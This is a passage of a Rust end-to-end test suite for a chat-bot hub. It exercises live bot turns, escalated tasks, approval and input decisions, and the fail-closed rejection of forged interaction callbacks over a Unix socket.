    let (sub, mut inbound_rx) = e
        .bot_wire
        .subscribe(SubscribeReq {
            from: steve_channel_api::SubscribeFrom::Now,
        })
        .await
        .expect("subscribe bot UDS");

    // ── 1A: Real production inline Bot live turn (inbound_v2 -> converse -> steve-core -> conv_deliver) ──
    let mut bot_self = bound.effective_hello().self_principal;
    // Use a display label distinct from the default Hub bot name ("steve") so `steve-core`'s
    // explicit `@<bot>` shortcut does not bypass the router on inline-answer turns.
    bot_self.display_name = Some("OpsHelper".into());
    let mention_bot = |text: &str| {
        MessageContent::from_blocks(
            vec![ContentBlock::Paragraph {
                inlines: vec![
                    InlineNode::Mention {
                        target: MentionTarget::User {
                            principal: bot_self.clone(),
                            is_self: true,
                        },
                    },
                    InlineNode::Text {
                        text: format!(" {text}"),
                    },
                ],
            }],
            steve_channel_api::ContentProvenance::default(),
        )
    };
    let owner = PrincipalRef::human(DEFAULT_OWNER_ID, "Owner");
    let inline_trigger_loc = e.bot_fake.inject_message(
        DEFAULT_DIRECT_SPACE,
        owner.clone(),
        ActorOrigin::Peer,
        mention_bot("请确认构建参数是否正常"),
        None,
        None,
    );
    let inline_env = recv_uds_envelope(&mut inbound_rx, &e.bot_wire, &sub.subscription, |p| {
        matches!(p, InboundEvent::MessageCreated(_))
    })
    .await;
    let inline_out = inbound_v2::handle_envelope(&e.channels, &e.ws, &bound, inline_env)
        .await
        .expect("handle real inline MessageCreated");
    let inline_cm_id = match inline_out {
        InboundV2Outcome::StoredMessage { message_id, .. } => message_id,
        other => panic!("expected StoredMessage, got {other:?}"),
    };

    // Wait for real `converse` + `steve-core` + `conv_reply` + B1 Disclosure + `conv_deliver`
    // to open AND close the Bot live turn over UDS and persist `chan_out` automatically!
    let deadline = tokio::time::Instant::now() + Duration::from_secs(15);
    loop {
        let turn_done = e.bot_fake.live_turns().iter().any(|t| {
            t.req.target.reply_to.as_ref() == Some(&inline_trigger_loc)
                && t.terminal_status == Some(TurnTerminalStatus::Completed)
        });
        let chan_out_recorded = turn_done
            && e.store
                .messages()
                .list(&e.ws, &conv_space(&space_id), 20)
                .is_ok_and(|msgs| {
                    msgs.iter()
                        .any(|m| m.author == "steve" && m.meta.get("chan_out").is_some())
                });
        if chan_out_recorded {
            break;
        }
        if tokio::time::Instant::now() >= deadline {
            let conv = e
                .store
                .messages()
                .list(&e.ws, &conv_space(&space_id), 20)
                .unwrap_or_default();
            let turns = e.bot_fake.live_turns();
            panic!(
                "timed out waiting for inline Bot live turn!\ninline_cm_id={inline_cm_id}\nlive_turns={turns:#?}\nconv_msgs={conv:#?}"
            );
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }

    let inline_turn = e
        .bot_fake
        .live_turns()
        .into_iter()
        .find(|t| t.req.target.reply_to.as_ref() == Some(&inline_trigger_loc))
        .expect("inline live turn recorded over UDS");
    assert_eq!(inline_turn.req.target.thread, ThreadTarget::MainTimeline);
    assert!(
        inline_turn
            .final_markdown
            .as_deref()
            .is_some_and(|s| s.contains("已排查完成：构建参数已校验正常。")),
        "expected composed answer in closed live turn: {:?}",
        inline_turn.final_markdown
    );
    assert!(
        e.bot_fake
            .stored_message(&inline_trigger_loc)
            .expect("inline trigger stored")
            .reactions
            .is_empty(),
        "normal Bot live card must attach zero reactions on trigger"
    );
    // Verify `chan_messages` + B1 Disclosure `reply_basis` were persisted for the closed turn.
    let primary_ext = inline_turn
        .handle
        .locator
        .as_ref()
        .expect("inline card locator")
        .platform_id
        .as_ref()
        .expect("inline card platform_id")
        .as_str()
        .to_owned();
    let inline_out_row = e
        .store
        .read(|r| dialogue::by_external(r, &space_id, &primary_ext))
        .expect("query persisted inline reply")
        .expect("inline live turn persisted in chan_messages");
    let basis = e
        .store
        .read(|r| steve_channels::basis::of_message(r, &e.ws, &inline_out_row.id))
        .expect("query reply_basis")
        .expect("B1 Disclosure reply_basis persisted for Bot live turn");
    assert_eq!(basis.verdict, "pass");

    // Verify `messages.meta.chan_out.status == "sent"` in `chan:<space_id>`.
    let conv_msgs = e
        .store
        .messages()
        .list(&e.ws, &conv_space(&space_id), 20)
        .expect("list chan:<space> messages");
    assert!(
        conv_msgs
            .iter()
            .any(|m| m.author == "steve" && m.meta["chan_out"]["status"] == "sent"),
        "expected sent chan_out status in chan:<space_id>: {conv_msgs:?}"
    );

    // ── 1B: Real production escalated Item + Bus WorkLiveEvent -> v2_turn_router -> HTTP finish ──
    let item_trigger_loc = e.bot_fake.inject_message(
        DEFAULT_DIRECT_SPACE,
        owner.clone(),
        ActorOrigin::Peer,
        mention_bot("请创建事项：排查构建脚本回归并提交修复"),
        None,
        None,
    );
    let item_env = recv_uds_envelope(&mut inbound_rx, &e.bot_wire, &sub.subscription, |p| {
        matches!(p, InboundEvent::MessageCreated(_))
    })
    .await;
    inbound_v2::handle_envelope(&e.channels, &e.ws, &bound, item_env)
        .await
        .expect("handle real escalated-item MessageCreated");

    // Wait for real `steve-core` to create the Hub Item and real `conv_deliver` to bind
    // `task_channel_bindings` (`LiveTurn` + `active_turn_id`) while keeping the live card OPEN!
    let mut escalated_item_id = String::new();
    let mut escalated_turn_id_str = String::new();
    eventually_sync(
        "real steve-core + conv_deliver creates Item and binds open Bot live turn",
        || {
            let msgs = e
                .store
                .messages()
                .list(&e.ws, &conv_space(&space_id), 20)
                .unwrap_or_default();
            for m in &msgs {
                if let Some(iid) = m.item_id.as_deref()
                    && let Ok(Some(b)) = e.store.read(|r| bindings_repo::get(r, &e.ws, iid))
                    && b.active
                    && b.reporting_mode == TaskReportingMode::LiveTurn
                    && let Some(tid) = b.active_turn_id
                {
                    escalated_item_id = iid.to_owned();
                    escalated_turn_id_str = tid;
                    return true;
                }
            }
            false
        },
    )
    .await;

    let escalated_turn_id = TurnId::new(escalated_turn_id_str.clone());
    let origin_msg_id = escalated_turn_id_str
        .strip_prefix("turn_")
        .expect("turn id derived from origin msg id")
        .to_owned();
    let open_turn = e
        .bot_fake
        .live_turn(&escalated_turn_id)
        .expect("escalated Bot live turn opened over UDS");
    assert!(
        open_turn.terminal_status.is_none(),
        "escalated Item must keep Bot live card OPEN until task completes"
    );
    assert_eq!(
        open_turn.req.target.reply_to.as_ref(),
        Some(&item_trigger_loc)
    );

    // Publish REAL `WorkLiveEvent`s onto Hub's `Bus` with `space: Some("chan:<space_id>")` ->
    // real supervised `channels.v2_turn_router` routes them to `escalated_turn_id` over UDS!
    let ws_id = WorkspaceId::from(e.ws.as_str());
    let chan_conv = conv_space(&space_id);
    let mid = MessageId::from(origin_msg_id.as_str());
    e.bus.live(LiveEvent::Work(WorkLiveEvent::SteveProgress {
        ws: ws_id.clone(),
        space: Some(chan_conv.clone()),
        mid: mid.clone(),
        run: "run_e2e_1".into(),
        started_at: None,
        at: None,
        body: ThreadProgressKind::Plan {
            entries: vec![
                ThreadPlanEntry {
                    content: "拉取 CI 日志".into(),
                    status: ThreadPlanStatus::Completed,
                },
                ThreadPlanEntry {
                    content: "修复回归并跑单测".into(),
                    status: ThreadPlanStatus::InProgress,
                },
            ],
        },
    }));
    e.bus.live(LiveEvent::Work(WorkLiveEvent::SteveTool {
        ws: ws_id.clone(),
        space: Some(chan_conv.clone()),
        mid: mid.clone(),
        run: "run_e2e_1".into(),
        name: "bash".into(),
        brief: "cargo test".into(),
        ok: true,
        kind: "exec".into(),
        running: true,
        call: Some(1),
        started_at: None,
        at: None,
        description: String::new(),
        step_started_at: None,
        ms: None,
        excerpt: None,
        error: None,
    }));
    e.bus.live(LiveEvent::Work(WorkLiveEvent::SteveDraft {
        ws: ws_id,
        space: Some(chan_conv),
        mid,
        thought: "检查构建日志与回归原因".into(),
        text: "已定位到脚本参数回归，正在验证修复。".into(),
    }));

    eventually_sync(
        "real supervised channels.v2_turn_router forwards Bus WorkLiveEvents over UDS",
        || {
            e.bot_fake.live_turn(&escalated_turn_id).is_some_and(|t| {
                t.events.iter().any(|(_, ev)| {
                    matches!(
                        ev,
                        TurnEvent::ActivityStarted {
                            category: ToolCategory::Shell,
                            ..
                        }
                    )
                }) && t
                    .events
                    .iter()
                    .any(|(_, ev)| matches!(ev, TurnEvent::AnswerDelta { .. }))
            })
        },
    )
    .await;

    let mid_turn = e
        .bot_fake
        .live_turn(&escalated_turn_id)
        .expect("mid escalated turn");
    for pair in mid_turn.events.windows(2) {
        assert!(pair[1].0 > pair[0].0, "seq must increase strictly");
    }

    // Finish the REAL escalated Item via REAL Hub HTTP API -> Bus `WorkEvent::Item` ->
    // real supervised `channels.proactive_outbox` automatically closes the live turn over UDS!
    let finish_reason = "CI 已恢复绿灯：已修复参数传递回归并补齐回归单测。";
    e.finish_item_via_http(&escalated_item_id, finish_reason)
        .await;

    eventually_sync(
        "real Hub channels.proactive_outbox closes open Bot live turn over UDS",
        || {
            e.bot_fake
                .live_turn(&escalated_turn_id)
                .and_then(|t| t.terminal_status)
                .is_some()
        },
    )
    .await;

    let closed_turn = e
        .bot_fake
        .live_turn(&escalated_turn_id)
        .expect("closed escalated turn");
    assert_eq!(
        closed_turn.terminal_status,
        Some(TurnTerminalStatus::Completed)
    );
    assert_eq!(
        closed_turn.final_markdown.as_deref(),
        Some(finish_reason),
        "Hub must pass full untruncated final summary over UDS"
    );
    assert!(
        e.bot_fake
            .stored_message(&item_trigger_loc)
            .expect("item trigger stored")
            .reactions
            .is_empty(),
        "normal Bot live card close must still add zero reactions"
    );

    eventually_sync("escalated binding marked terminal_delivered=true", || {
        e.store
            .read(|r| bindings_repo::get(r, &e.ws, &escalated_item_id))
            .ok()
            .flatten()
            .is_some_and(|b| b.terminal_delivered && !b.active)
    })
    .await;
    // R2-B1 #3: LiveTurn terminal delivery closes the active turn card cleanly without a duplicate
    // ReturnToSource proactive message or open `chan_message` decision.
    assert_eq!(
        e.bot_fake
            .sent_messages()
            .iter()
            .filter(|(req, _)| {
                req.target.space_id.as_str() == DEFAULT_DIRECT_SPACE
                    && req.content.plain_fallback.contains(finish_reason)
            })
            .count(),
        0,
        "finished LiveTurn item must not emit a duplicate SendIntent completion message"
    );
    assert!(
        !e.store
            .decisions()
            .open(&e.ws)
            .expect("list open decisions")
            .into_iter()
            .any(|d| {
                d.item_id.as_deref() == Some(&escalated_item_id) && d.subject_type == "chan_message"
            }),
        "finished LiveTurn item must not leave an open duplicate chan_message decision"
    );

    // ── 1C: Long answer continuation (> 6000 chars) + card-open failure fallback ──
    let long_turn = TurnId::new("e2e_turn_long_answer");
    e.channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: long_turn.clone(),
                idempotency_key: IdempotencyKey::new("e2e-open-long"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
                space_kind: SpaceKind::Direct,
                existing_thread_id: Some(ThreadId::new("th_native_long")),
                trigger_locator: Some(inline_trigger_loc.clone()),
                trigger_message_id: Some(inline_cm_id.clone()),
                sender_account_id: None,
                requester: owner.clone(),
                owner_principal_ids: vec![],
                task_id: None,
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now + 100,
        )
        .await
        .expect("open long turn over UDS");

    let max_answer_chars = DEFAULT_LIVE_TURN_MAX_ANSWER_CHARS as usize;
    let long_answer =
        "这是一段用于端到端验证超长续写的详细分析段落。\n\n".repeat((max_answer_chars / 18) + 25);
    assert!(long_answer.chars().count() > max_answer_chars);
    let closed_long = e
        .channels
        .live_turns()
        .close_bot_turn(
            &bound,
            Some(&e.store),
            &long_turn,
            CloseBotTurnParams {
                idempotency_key: IdempotencyKey::new("e2e-close-long"),
                status: TurnTerminalStatus::Completed,
                final_markdown: Some(long_answer),
                error: None,
                usage: Some(TurnUsage {
                    elapsed_ms: Some(9_300),
                    context_used: Some(24_000),
                    context_window: Some(200_000),
                    input_tokens: Some(1_200),
                    cache_read_tokens: None,
                    cache_write_tokens: None,
                    output_tokens: Some(4_800),
                    reasoning_tokens: None,
                }),
                footer: Some(TurnFooter {
                    signature: Some("Steve".into()),
                    show_ai_mark: false,
                }),
            },
            now + 200,
        )
        .await
        .expect("close long turn over UDS");
    assert!(closed_long.answer_truncated_in_card);
    assert!(
        !closed_long.continuation_locators.is_empty(),
        "long answer must emit continuation messages over UDS"
    );
    let long_primary_ext = closed_long
        .primary_locator
        .as_ref()
        .and_then(|l| l.platform_id.as_ref())
        .map(|p| p.as_str())
        .expect("long primary platform_id");
    let primary_row = e
        .store
        .read(|r| dialogue::by_external(r, &space_id, long_primary_ext))
        .expect("query primary row")
        .expect("persisted primary chan_message");
    let v2_map = e
        .store
        .read(|r| load_v2_by_ids(r, &[primary_row.id.clone()], -1))
        .expect("load v2 content");
    assert!(v2_map.contains_key(&primary_row.id));

    // Card-open failure -> degrades cleanly to plain-text + fallback Ack -> replaced by Done (S7).
    let fb_trigger_loc = e.bot_fake.inject_message(
        DEFAULT_DIRECT_SPACE,
        owner.clone(),
        ActorOrigin::Peer,
        MessageContent::plain("卡片失败请降级纯文本"),
        None,
        None,
    );
    e.bot_fake.set_fail_live_turn_cards(true);
    let fb_turn = TurnId::new("e2e_turn_card_fallback");
    let fb_handle = e
        .channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: fb_turn.clone(),
                idempotency_key: IdempotencyKey::new("e2e-open-fb"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
                space_kind: SpaceKind::Direct,
                existing_thread_id: None,
                trigger_locator: Some(fb_trigger_loc.clone()),
                trigger_message_id: Some(inline_cm_id),
                sender_account_id: None,
                requester: owner.clone(),
                owner_principal_ids: vec![],
                task_id: None,
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now + 300,
        )
        .await
        .expect("open degraded turn over UDS");
    assert!(fb_handle.locator.is_none());
    let fb_after_open = e
        .bot_fake
        .stored_message(&fb_trigger_loc)
        .expect("fallback trigger stored");
    assert_eq!(
        fb_after_open.reactions.len(),
        1,
        "card-open failure must add fallback Ack reaction"
    );

    let fb_close = e
        .channels
        .live_turns()
        .close_bot_turn(
            &bound,
            Some(&e.store),
            &fb_turn,
            CloseBotTurnParams {
                idempotency_key: IdempotencyKey::new("e2e-close-fb"),
                status: TurnTerminalStatus::Completed,
                final_markdown: Some("降级后的完整纯文本回复。".into()),
                error: None,
                usage: None,
                footer: None,
            },
            now + 400,
        )
        .await
        .expect("close degraded turn over UDS");
    assert!(fb_close.primary_locator.is_some());
    assert!(!fb_close.degradations.is_empty());
    let fb_after_close = e
        .bot_fake
        .stored_message(&fb_trigger_loc)
        .expect("fallback trigger after close");
    assert_eq!(
        fb_after_close.reactions.len(),
        1,
        "degraded turn close must replace Ack with Done (no stale Ack)"
    );
    assert_eq!(
        fb_after_close.reactions[0].2,
        EmojiRef::unicode(SemanticReaction::Done.default_unicode())
    );
    e.bot_fake.set_fail_live_turn_cards(false);

    // ── 1D (R2-B2): Non-private group chat stays on plain-text path with ZERO Bot live turns ──
    let group_space = e.seed_space(
        &e.bot_conn_id,
        DEFAULT_GROUP_SPACE,
        "E2E Bot Group",
        None,
        now + 500,
    );
    e.channels
        .sync_space_members_v2(&e.ws, &e.bot_conn_id, DEFAULT_GROUP_SPACE)
        .await
        .expect("sync_space_members_v2 group");
    e.configure_space_reply_rule(&group_space, now + 500);

    let group_trigger_loc = e.bot_fake.inject_message(
        DEFAULT_GROUP_SPACE,
        owner,
        ActorOrigin::Peer,
        mention_bot("请在群里确认构建参数状态"),
        None,
        None,
    );
    let group_env = recv_uds_envelope(&mut inbound_rx, &e.bot_wire, &sub.subscription, |p| {
        matches!(
            p,
            InboundEvent::MessageCreated(m) if m.locator.space_id.as_str() == DEFAULT_GROUP_SPACE
        )
    })
    .await;
    inbound_v2::handle_envelope(&e.channels, &e.ws, &bound, group_env)
        .await
        .expect("handle group MessageCreated");
    eventually_sync(
        "non-private group reply delivered without Bot live turn",
        || {
            e.store
                .messages()
                .list(&e.ws, &conv_space(&group_space), 10)
                .is_ok_and(|msgs| {
                    msgs.iter()
                        .any(|m| m.author == "steve" && m.meta["chan_out"]["status"] == "sent")
                })
        },
    )
    .await;
    assert!(
        e.bot_fake
            .live_turns()
            .iter()
            .all(|t| t.req.target.space_id.as_str() != DEFAULT_GROUP_SPACE),
        "R2-B2: non-private group space must NEVER open a Bot live turn card"
    );

    // ── 1E (R2-B3/NB1): Hydrated HTTP GET /api/conversations/{space}/record ──
    inbound_v2::handle_envelope(
        &e.channels,
        &e.ws,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_e2e_group_rx"),
            cursor: None,
            occurred_at: TimestampMs::new(now + 600),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now + 600),
            payload: InboundEvent::ReactionChanged(ReactionChangedEvent {
                target: group_trigger_loc,
                actor: PrincipalRef::human(DEFAULT_PEER_ID, "Ada"),
                actor_origin: ActorOrigin::Peer,
                emoji: EmojiRef::Custom {
                    key: "rocket".into(),
                    shortcode: "rocket".into(),
                    asset: None,
                },
                op: ReactionOp::Add,
                reaction_id: None,
            }),
        },
    )
    .await
    .expect("ingest group custom reaction");
    inbound_v2::handle_envelope(
        &e.channels,
        &e.ws,
        &bound,
        InboundEnvelope {
            event_id: EventId::new("ev_e2e_group_sys"),
            cursor: None,
            occurred_at: TimestampMs::new(now + 610),
            time_precision_ms: 1,
            received_at: TimestampMs::new(now + 610),
            payload: InboundEvent::SystemNotice(SystemNoticeEvent {
                space_id: RemoteSpaceId::new(DEFAULT_GROUP_SPACE),
                thread_id: None,
                notice_kind: SystemNoticeKind::MemberJoined,
                actor: Some(PrincipalRef::human(DEFAULT_PEER_ID, "Ada")),
                content: MessageContent::plain("Ada joined the group"),
            }),
        },
    )
    .await
    .expect("ingest group system notice");

    let (rec_status, rec_body) = e
        .call(
            "GET",
            &format!("/api/conversations/{}/record", conv_space(&group_space)),
            None,
        )
        .await;
    assert_eq!(
        rec_status, 200,
        "GET conversation record failed: {rec_body}"
    );
    let records = rec_body["records"]
        .as_array()
        .expect("records array in GET /api/conversations/{space}/record");
    assert!(
        records.iter().any(|r| {
            r["content_v2"]["plain_fallback"].is_string()
                && r["reactions"].as_array().is_some_and(|arr| {
                    arr.iter()
                        .any(|rx| rx["emoji"] == ":rocket:" && rx["emoji_ref"]["kind"] == "custom")
                })
        }),
        "R2-B3/NB1: record response must hydrate content_v2 + custom emoji reactions: {rec_body}"
    );
    assert!(
        records.iter().any(|r| r["kind"] == "system_notice"),
        "R2-B3/NB1: record response must include hydrated system_notice row: {rec_body}"
    );

    // Verify real Hub Prometheus boundary metrics were recorded across wire + router + live_turn layers.
    let prom = steve_hub::metrics::render().expect("Prometheus metrics installed");
    assert!(
        prom.contains("steve_plugin_calls_total") && prom.contains("fake_bot_e2e"),
        "missing UDS wire steve_plugin_calls_total metric"
    );
    assert!(
        prom.contains("steve_channel_live_turn_opened_total"),
        "missing steve_channel_live_turn_opened_total metric"
    );
    assert!(
        prom.contains("steve_channel_live_turn_closed_total"),
        "missing steve_channel_live_turn_closed_total metric"
    );
    assert!(
        prom.contains("steve_channel_live_turn_events_total"),
        "missing steve_channel_live_turn_events_total metric"
    );
    assert!(
        prom.contains("steve_channel_v2_turn_router_events_total"),
        "missing steve_channel_v2_turn_router_events_total metric"
    );
    eprintln!(
        "[e2e] Scenario 1 PASS: real inbound_v2 -> steve-core -> conv_deliver + Bus v2_turn_router + HTTP finish + continuation + fallback + metrics"
    );
}

/// Scenario 2: Bidirectional Hub <-> IM Decisions, fail-closed UDS callbacks through REAL
/// `inbound_v2::handle_envelope`, `TurnStop` cascade, and REAL `CoreDomain::shutdown()` (B2 + B10):
/// - 2A: Real Hub `Decision(approve/tool_call)` -> `WorkEvent::Decision` -> real supervised
///   `channels.proactive_outbox` automatically pushes `turns.prompt_approval` over UDS;
/// - 2B: Wrong actor, wrong space, wrong card locator over real UDS `changes.batch` -> REAL
///   `inbound_v2::handle_envelope` rejects fail-closed while Hub `Decision` remains `Open`;
/// - 2C: Authorized `ApprovalDecide(AllowOnce)` from linked owner over real UDS `changes.batch`
///   -> REAL `inbound_v2::handle_envelope` settles BOTH IM card (`Approved`) AND Hub `Decision`
///   in SQLite (`DecisionStatus::Resolved`, `choice == "a"`);
/// - 2D: Real Hub `Decision(ask/question)` -> `channels.proactive_outbox` pushes `turns.prompt_input`
///   over UDS -> REAL Hub HTTP `POST /api/decisions/{id}` -> `WorkEvent::Decision` ->
///   `channels.proactive_outbox` automatically settles IM card (`turns.settle_input(Submitted)`);
/// - 2E: Authorized `TurnStop` over real UDS `changes.batch` -> REAL `inbound_v2::handle_envelope`
///   cancels turn token, closes card (`Cancelled`), and cascade-cancels pending approval;
/// - 2F (B10): REAL `e.domain.shutdown().await` terminalizes remaining active Bot turn over UDS
///   BEFORE connection lifecycles, jobs, or plugin processes shut down!
#[tokio::test(flavor = "multi_thread")]
async fn e2e_bot_bidirectional_decisions_fail_closed_callbacks_stop_and_real_hub_shutdown_over_uds()
{
    let e = IsolatedHubEnv::start().await;
    let now = e.channels.now();

    let (space_id, trigger_cm_id) = e.seed_private_owner_dm_space_and_trigger(
        &e.bot_conn_id,
        DEFAULT_DIRECT_SPACE,
        "E2E Bot Security",
        "om_bot_sec_1",
        "部署新版本",
        None,
        now,
    );
    let item_id = e.create_active_item("部署新版本", "执行生产滚动发布");
    e.store
        .write(|w| {
            bindings_repo::bind(
                w,
                &BindTaskChannel {
                    task_id: &item_id,
                    workspace_id: &e.ws,
                    connection_id: &e.bot_conn_id,
                    space_id: &space_id,
                    thread_key: None,
                    root_message_id: Some(&trigger_cm_id),
                    status_message_id: None,
                    reporting_mode: TaskReportingMode::LiveTurn,
                    requester_principal_id: Some(DEFAULT_PEER_ID),
                    requester_name: Some("Ada"),
                    now_ms: now,
                },
            )?;
            Ok::<_, StoreError>(())
        })
        .expect("bind item for decision flow");

    let bound = e
        .channels
        .drivers()
        .get(&e.bot_conn_id)
        .expect("bot wire driver");
    let requester = PrincipalRef::human(DEFAULT_PEER_ID, "Ada");
    let owner = PrincipalRef::human(DEFAULT_OWNER_ID, "Owner");

    // Subscribe to real UDS `changes.batch` push stream from the fake plugin server.
    let (sub, mut inbound_rx) = e
        .bot_wire
        .subscribe(SubscribeReq {
            from: steve_channel_api::SubscribeFrom::Now,
        })
        .await
        .expect("subscribe over UDS");

    // Open active turn bound to `item_id`.
    let turn_id = TurnId::new("e2e_turn_interactive");
    e.channels
        .live_turns()
        .open_bot_turn(
            &bound,
            Some(&e.store),
            OpenBotTurnParams {
                turn_id: turn_id.clone(),
                idempotency_key: IdempotencyKey::new("e2e-int-open-1"),
                workspace_id: e.ws.clone(),
                connection_id: e.bot_conn_id.clone(),
                hub_space_id: space_id.clone(),
                remote_space_id: RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
                space_kind: SpaceKind::Direct,
                existing_thread_id: None,
                trigger_locator: None,
                trigger_message_id: Some(trigger_cm_id.clone()),
                sender_account_id: None,
                requester: requester.clone(),
                owner_principal_ids: vec![PrincipalId::new(DEFAULT_OWNER_ID)],
                task_id: Some(item_id.clone()),
                placement: BotPlacementPolicy::default(),
                can_stop: true,
                locale: Some("zh-CN".to_owned()),
            },
            now,
        )
        .await
        .expect("open interactive turn");

    // ── 2A: Create REAL Hub approval Decision -> real supervised `channels.proactive_outbox` sends UDS card ──
    let apr_dec = e
        .store
        .decisions()
        .create(&NewDecision {
            workspace_id: e.ws.clone(),
            kind: "approve".to_owned(),
            subject_type: "action".to_owned(),
            subject_id: "deploy_prod".to_owned(),
            item_id: Some(item_id.clone()),
            session_id: None,
            question: "允许发布新镜像到生产环境？".to_owned(),
            question_template: None,
            draft: None,
            options: Some(vec!["yes".to_owned(), "no".to_owned()]),
            requested_by: e.bot_id.clone(),
            source: None,
            wait: None,
            card: None,
        })
        .expect("create real approval decision")
        .expect("approval decision row");
    let approval_req_id = PromptRequestId::new(format!("apr_{}", apr_dec.id));
    eventually_sync(
        "real channels.proactive_outbox pushes approval card over UDS",
        || e.bot_fake.approval_prompt(&approval_req_id).is_some(),
    )
    .await;
    let approval_locator = e
        .bot_fake
        .approval_prompt(&approval_req_id)
        .expect("approval stored")
        .receipt
        .locator;

    // ── 2B: Fail-closed tampered UDS callbacks fed into REAL `inbound_v2::handle_envelope` ──
    let (apr_action_id, apr_values) = InteractionAction::ApprovalDecide {
        request_id: approval_req_id.clone(),
        decision: ApprovalDecisionKind::AllowOnce,
    }
    .to_action_and_values();

    let forged_cases = [
        (
            "ix_wrong_actor",
            PrincipalRef::human("u_intruder", "Intruder"),
            RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
            approval_locator.clone(),
            "actor_mismatch",
            NoticeCode::ActionUnauthorized,
        ),
        (
            "ix_wrong_space",
            owner.clone(),
            RemoteSpaceId::new("oc_wrong_space"),
            approval_locator.clone(),
            "space_mismatch",
            NoticeCode::ActionUnauthorized,
        ),
        (
            "ix_wrong_msg",
            owner.clone(),
            RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
            MessageLocator::both(DEFAULT_DIRECT_SPACE, "src_forged", "om_forged_card"),
            "message_mismatch",
            NoticeCode::ActionUnauthorized,
        ),
        (
            "ix_unlinked_requester",
            requester.clone(),
            RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
            approval_locator.clone(),
            "unlinked_actor",
            NoticeCode::ActionUnauthorized,
        ),
    ];
    for (ix_id, actor, space, target, expected_reason, expected_code) in forged_cases {
        e.bot_fake.inject_interaction(InteractionEvent {
            interaction_id: InteractionId::new(ix_id),
            deadline_ms: 2_500,
            space_id: space,
            thread_id: None,
            target,
            actor,
            action_id: apr_action_id.clone(),
            values: apr_values.clone(),
        });
        let env = recv_uds_envelope(&mut inbound_rx, &e.bot_wire, &sub.subscription, |p| {
            matches!(p, InboundEvent::InteractionTriggered(_))
        })
        .await;
        let outcome = inbound_v2::handle_envelope(&e.channels, &e.ws, &bound, env)
            .await
            .expect("handle forged interaction");
        assert_eq!(
            outcome,
            InboundV2Outcome::InteractionHandled(HandledInteraction::Rejected {
                reason: expected_reason,
                code: expected_code,
            })
        );
    }
    assert!(
        e.bot_fake
            .approval_prompt(&approval_req_id)
            .expect("approval exists")
            .outcome
            .is_none(),
        "forged callbacks must never settle the approval card"
    );
    assert_eq!(
        e.store
            .decisions()
            .get(&apr_dec.id)
            .expect("read decision")
            .expect("decision exists")
            .status,
        DecisionStatus::Open,
        "forged callbacks must leave Hub Decision Open"
    );

    // ── 2C: Authorized IM approval over UDS -> REAL `inbound_v2` settles IM card AND Hub Decision ──
    e.bot_fake.inject_interaction(InteractionEvent {
        interaction_id: InteractionId::new("ix_auth_allow"),
        deadline_ms: 2_500,
        space_id: RemoteSpaceId::new(DEFAULT_DIRECT_SPACE),
        thread_id: None,
        target: approval_locator,
        actor: owner.clone(),
        action_id: apr_action_id,
        values: apr_values,
    });
    let auth_env = recv_uds_envelope(&mut inbound_rx, &e.bot_wire, &sub.subscription, |p| {
        matches!(p, InboundEvent::InteractionTriggered(_))
    })
    .await;
    let auth_out = inbound_v2::handle_envelope(&e.channels, &e.ws, &bound, auth_env)
        .await
        .expect("handle authorized approval");
    assert_eq!(
        auth_out,
        InboundV2Outcome::InteractionHandled(HandledInteraction::ApprovalDecided {
            request_id: approval_req_id.clone(),
            decision_id: Some(apr_dec.id.clone()),
            turn_id: Some(turn_id.clone()),
            decision: ApprovalDecisionKind::AllowOnce,
        })
    );
    assert_eq!(
        e.bot_fake
            .approval_prompt(&approval_req_id)
            .and_then(|p| p.outcome),
        Some(ApprovalOutcome::Approved)
    );
    let settled_dec = e
        .store
        .decisions()
        .get(&apr_dec.id)
        .expect("read settled decision")
        .expect("decision exists");
    assert_eq!(
        settled_dec.status,
        DecisionStatus::Resolved,
        "IM approval callback must settle real Hub Decision via CoreThread::resolve_decision"
    );
    assert_eq!(
        settled_dec.result["approved"],
        json!(true),
        "expected approved=true in Hub Decision result: {:?}",
        settled_dec.result
    );

    // ── 2D: Real Hub `ask` Decision -> UDS prompt_input -> REAL HTTP settle -> UDS settle_input ──
    let ask_dec = e
        .store
        .decisions()
        .create(&NewDecision {
            workspace_id: e.ws.clone(),
            kind: "ask".to_owned(),
            subject_type: "question".to_owned(),
            subject_id: "release_window".to_owned(),
            item_id: Some(item_id.clone()),
            session_id: None,
            question: "请选择发布时段".to_owned(),
            question_template: None,
            draft: None,
            options: Some(vec!["now".to_owned(), "night".to_owned()]),
            requested_by: e.bot_id.clone(),
            source: None,
            wait: None,
            card: None,
        })
        .expect("create real human-input decision")
        .expect("ask decision row");
    let input_req_id = PromptRequestId::new(format!("ask_{}", ask_dec.id));
    eventually_sync(
        "real channels.proactive_outbox pushes human-input card over UDS",
        || e.bot_fake.human_input_prompt(&input_req_id).is_some(),
    )
    .await;

    let (st_res, res_body) = e
        .call(
            "POST",
            &format!("/api/decisions/{}", ask_dec.id),
            Some(json!({"choice": "now", "text": "立即滚动发布"})),
        )
        .await;
    assert_eq!(st_res, 200, "POST /api/decisions/{{id}} failed: {res_body}");

    eventually_sync(
        "real Hub HTTP decision resolution settles IM human-input card over UDS",
        || {
            e.bot_fake
                .human_input_prompt(&input_req_id)
                .and_then(|p| p.outcome)
                == Some(HumanInputOutcome::Submitted)
        },
    )
    .await;

    // ── 2D-deny (R2-B1 #1): Hub-side deny settles IM approval card as Denied over UDS ──
    // 1) approve/action via REAL HTTP POST /api/decisions/{id}
    let deny_act = e
        .store
        .decisions()
